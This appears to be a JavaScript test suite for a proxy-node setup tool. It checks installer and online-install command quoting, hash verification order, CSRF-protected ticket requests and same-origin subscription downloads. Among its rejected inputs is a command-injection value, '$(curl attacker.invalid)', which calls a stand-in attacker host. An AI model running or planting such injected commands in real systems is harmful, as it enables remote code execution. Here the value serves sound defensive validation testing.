import assert from 'node:assert/strict'
import { loadDataModules } from './data-test-loader.mjs'
const modules = await loadDataModules()
try {
 const { installerCommand, installerInput, installerPlatformSupported, onlineCommand, onlineEndpointValid } = await modules.load('data/installer')
 const { createNodeSetup, leaveEnrollment, takeEnrollment } = await modules.load('data/node-setup')
 const { createQuickSetup } = await modules.load('data/quick-setup')
 const { controlledPath, createHTTP, subscriptionFile } = await modules.load('data/http')
 const { newMutation } = await modules.load('data/mutation')
 const id = p => `${p}_${'1'.repeat(32)}`, pin = { id: id('setup'),revision: 1,digest: 'a'.repeat(64) }, signal = new AbortController().signal
 const choices = { protocol: 'vless',listen_address: '0.0.0.0',requested_port: 0,pool_first: 23000,pool_last: 23003,advertise_host: '192.0.2.10',reality_destination: '192.0.2.20:4443',server_names: ['test.example'],dns: { bootstrap: ['192.0.2.53'],resolvers: ['192.0.2.53'],ipv6: false },canary: { host: '192.0.2.20',port: 8080 },allowed_next_nodes: [] }
 const plan = { contract: 'meshstrata.setup.v1',node_id: id('node'),node_revision: 1,plan: pin,expires_at: new Date(Date.now()+60000).toISOString(),choices }
 const token = 'z'.repeat(43), material = { node_id: id('node'),revision: 1,token,expires_at: new Date(Date.now()+60000).toISOString(),controller_url: 'https://control.example:9443',ca_pem: 'public-ca',ca_fingerprint: 'a'.repeat(64),ignored_secret: 'not_projected' }
 const options = { system: 'systemd',controller: material.controller_url,trustKey: "/media/trusted/release's.pub",trustHash: 'b'.repeat(64),installerHash: 'c'.repeat(64),caFile: '/media/trusted/ca.pem',caFingerprint: 'a'.repeat(64),apiEndpoint: '192.0.2.1:8443',inputFile: '/secure/node-setup.input',protectEndpoints: ['127.0.0.1:8081'],protectNetworks: ['198.18.0.0/16'],protectInterfaces: ['tun0'] }
 const command = installerCommand(options)
 assert.ok(command.startsWith('sudo ')); assert.ok(command.includes("release'\\''s.pub")); assert.ok(!command.includes(token)); assert.ok(command.includes('--input-stdin')); assert.ok(command.includes("'--installer-sha256' '"+options.installerHash+"'")); assert.notEqual(options.installerHash,options.trustHash); assert.notEqual(options.installerHash,options.caFingerprint)
 assert.ok(!installerCommand({ ...options,system: 'openrc' }).startsWith('sudo'))
 for (const change of [{ controller: 'http://control.example' },{ controller: 'https://control.example/?token=secret' },{ controller: 'https://u:p@control.example' },{ inputFile: '/secure/a\nb' },{ inputFile: 'relative' },{ trustHash: 'untrusted' },...['',undefined,'g'.repeat(64),'a'.repeat(63),'A'.repeat(64),'a'.repeat(65),'a'.repeat(63)+'\n'].map(installerHash => ({ installerHash })),{ apiEndpoint: 'api.example:8443' },{ protectEndpoints: ['999.0.0.1:3'] },{ protectNetworks: ['0.0.0.0/99'] },{ protectNetworks: ['192.0.2.1/24'] },{ protectNetworks: ['0.0.0.0/0/'] },{ protectEndpoints: ['224.0.0.1:3'] },{ protectInterfaces: ['a'.repeat(16)] },{ protectInterfaces: ['$(unsafe)'] }]) assert.throws(() => installerCommand({ ...options,...change }))
 for (const [system,first,accepted] of [['openrc',1023,false],['openrc',1024,true],['systemd',1,true],['systemd',1023,true],['openrc',0,false],['openrc',1024.5,false]]) assert.equal(installerPlatformSupported(system,{ pool_first: first }),accepted)
 assert.ok(installerCommand({ ...options,protectNetworks: ['0.0.0.0/0','192.0.2.0/24','192.0.2.10/32'],protectInterfaces: ['a'.repeat(15)] }))
 assert.deepEqual(JSON.parse(installerInput(plan,token)),{ contract: 'meshstrata.setup.v1',plan,enrollment_token: token })
 assert.equal(JSON.parse(installerInput(plan,'')).enrollment_token,'')
 assert.throws(() => installerInput({ ...plan,expires_at: '2000-01-01T00:00:00Z' },token))
 assert.throws(() => installerInput(plan,'invalid'))

 const ticket = 'b'.repeat(64), sha256 = 'c'.repeat(64), origin = material.controller_url
 const redeemURL = `${origin}/api/v1/node-install`
 for (const system of ['systemd','openrc']) {
   const line = onlineCommand(origin,ticket,sha256,system)
   assert.ok(line.includes(`printf %s '${ticket}' |`))
   assert.ok(line.includes(`-o bundle.tar`))
   assert.ok(line.includes('--data-binary @-'))
   assert.ok(line.includes(redeemURL))
   assert.ok(line.includes('/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin'))
   assert.ok(!line.includes(token) && !line.includes(`${redeemURL}?`) && !line.includes('--insecure'))
   assert.equal(line.includes('sudo sh -c'),system === 'systemd')
   assert.ok(line.indexOf(`"${sha256}  bundle.tar" | sha256sum -c -`) < line.indexOf('tar -xf bundle.tar'))
   assert.ok(line.indexOf('tar -xf bundle.tar') < line.indexOf('sh ./run.sh'))
 }
 for (const invalidOrigin of ['not a URL','http://control.example','https://control.example/','https://control.example/?ticket=test','https://user@control.example']) {
   assert.throws(() => onlineCommand(invalidOrigin,ticket,sha256,'systemd'))
 }
 for (const invalid of ['a'.repeat(63),'a'.repeat(65),'A'.repeat(64),'a'.repeat(63)+'\n',"$(curl attacker.invalid)"]) {
   assert.throws(() => onlineCommand(origin,invalid,sha256,'systemd'))
   assert.throws(() => onlineCommand(origin,ticket,invalid,'systemd'))
 }
 assert.throws(() => onlineCommand(origin,ticket,sha256,'unsupported'))
 assert.ok(onlineEndpointValid('192.0.2.1:8443'))
 for (const invalid of ['example.com:443','[::1]:443','0.0.0.0:443','224.0.0.1:443','192.0.2.1:0','192.0.2.1:65536']) assert.ok(!onlineEndpointValid(invalid))

 const calls = []
 let responder = () => material
 const api = createHTTP({ csrf: () => 'csrf',fetcher: async (path,request) => { calls.push({ path,...request }); return new Response(JSON.stringify(responder()),{ status: 200,headers: { 'Content-Type': 'application/json' } }) } })
 const services = { api,read: {},session: {},capabilities: {} }, n = createNodeSetup(services), q = createQuickSetup(services), mutation = newMutation(0)
 const created = await n.create('safe','192.0.2.10:9443','192.0.2.10',mutation,signal)
 assert.equal(created.token,token); assert.equal(created.ignored_secret,undefined)
 assert.equal(JSON.parse(calls.at(-1).body).idempotency_key,mutation.idempotency_key)
 leaveEnrollment(services,created); assert.equal(takeEnrollment(services,id('node')).token,token); assert.equal(takeEnrollment(services,id('node')),undefined)
 leaveEnrollment(services,created); api.invalidate(); assert.equal(takeEnrollment(services,id('node')),undefined)
 leaveEnrollment(services,{ ...created,expires_at: '2000-01-01T00:00:00Z' }); assert.equal(takeEnrollment(services,id('node')),undefined)
 responder = () => plan
 const intent = q.planIntent(id('node'),choices,newMutation(1),signal)
 await intent.execute(signal); const original = calls.at(-1).body; await intent.execute(signal); assert.equal(calls.at(-1).body,original); assert.ok(!JSON.stringify(intent).includes(choices.reality_destination)); api.invalidate(); await assert.rejects(intent.execute(signal),e => e.problem.code === 'SESSION_CHANGED')
 responder = () => ({ ...plan,node_id: id('other') }); await assert.rejects(q.planIntent(id('node'),choices,newMutation(1),signal).execute(signal),e => e.problem.code === 'INVALID_API_RESPONSE')
 const ticketPath = `/api/v1/nodes/${id('node')}/install-ticket`
 const ticketResponse = { ticket,sha256,expires_at: plan.expires_at }
 responder = () => ({ ...ticketResponse,enrollment_token: token })
 assert.deepEqual(await n.ticket({ id: id('node') },pin,options.apiEndpoint,signal),ticketResponse)
 assert.equal(calls.at(-1).path,ticketPath)
 assert.equal(calls.at(-1).headers['X-CSRF-Token'],'csrf')
 assert.equal(calls.at(-1).cache,'no-store')
 assert.deepEqual(JSON.parse(calls.at(-1).body),{ plan: pin,api_endpoint: options.apiEndpoint })
 for (const [path,method] of [[ticketPath,'GET'],[`${ticketPath}?token=hidden`,'POST'],['/api/v1/node-install','POST']]) {
   assert.throws(() => controlledPath(path,method))
 }
 responder = () => ({ ...ticketResponse,sha256: 'bad' })
 await assert.rejects(n.ticket({ id: id('node') },pin,options.apiEndpoint,signal),e => e.problem.code === 'INVALID_API_RESPONSE')

 const download_url = `${origin}/subscriptions/v1/config/${token}`
 const yaml = 'proxies:\n  - name: example\n    type: vless\n'
 const originalFetch = globalThis.fetch
 try {
   let calls = 0, response = () => new Response(yaml,{ headers: { 'Content-Type': 'application/yaml; charset=utf-8' } })
   globalThis.fetch = async (target,options) => {
     calls++
     assert.equal(target,download_url)
     assert.deepEqual(options,{ signal,mode: 'same-origin',credentials: 'omit',cache: 'no-store',referrerPolicy: 'no-referrer',redirect: 'error' })
     return response()
   }
   assert.equal(await (await subscriptionFile(origin,{ download_url },signal)).text(),yaml)
   for (const invalid of [download_url.replace(origin,'https://other.example'), `${download_url}?token=test`, `${download_url}#fragment`]) {
     await assert.rejects(subscriptionFile(origin,{ download_url: invalid },signal),e => e.problem.code === 'INVALID_API_RESPONSE')
   }
   assert.equal(calls,1)
   response = () => new Response(yaml,{ status: 404,headers: { 'Content-Type': 'application/yaml' } })
   await assert.rejects(subscriptionFile(origin,{ download_url },signal),e => e.problem.code === 'CONFIG_UNAVAILABLE' && e.status === 404)
   response = () => new Response('<html>',{ headers: { 'Content-Type': 'text/html' } })
   await assert.rejects(subscriptionFile(origin,{ download_url },signal),e => e.problem.code === 'CONFIG_UNAVAILABLE')
   response = () => new Response('',{ headers: { 'Content-Type': 'application/yaml' } })
   await assert.rejects(subscriptionFile(origin,{ download_url },signal),e => e.problem.code === 'INVALID_API_RESPONSE')
 } finally { globalThis.fetch = originalFetch }
 console.log('B09 data checks passed: public command quoting/validation, action-only typed input, empty-token identity reuse, sensitive projection/handoff expiry and session clearing, exact plan replay/session guard and node association.')
 console.log('Online install and Mihomo download checks passed: command validation and verification order, authenticated ticket requests, exact same-origin YAML with credentials omitted.')
} finally { await modules.cleanup() }
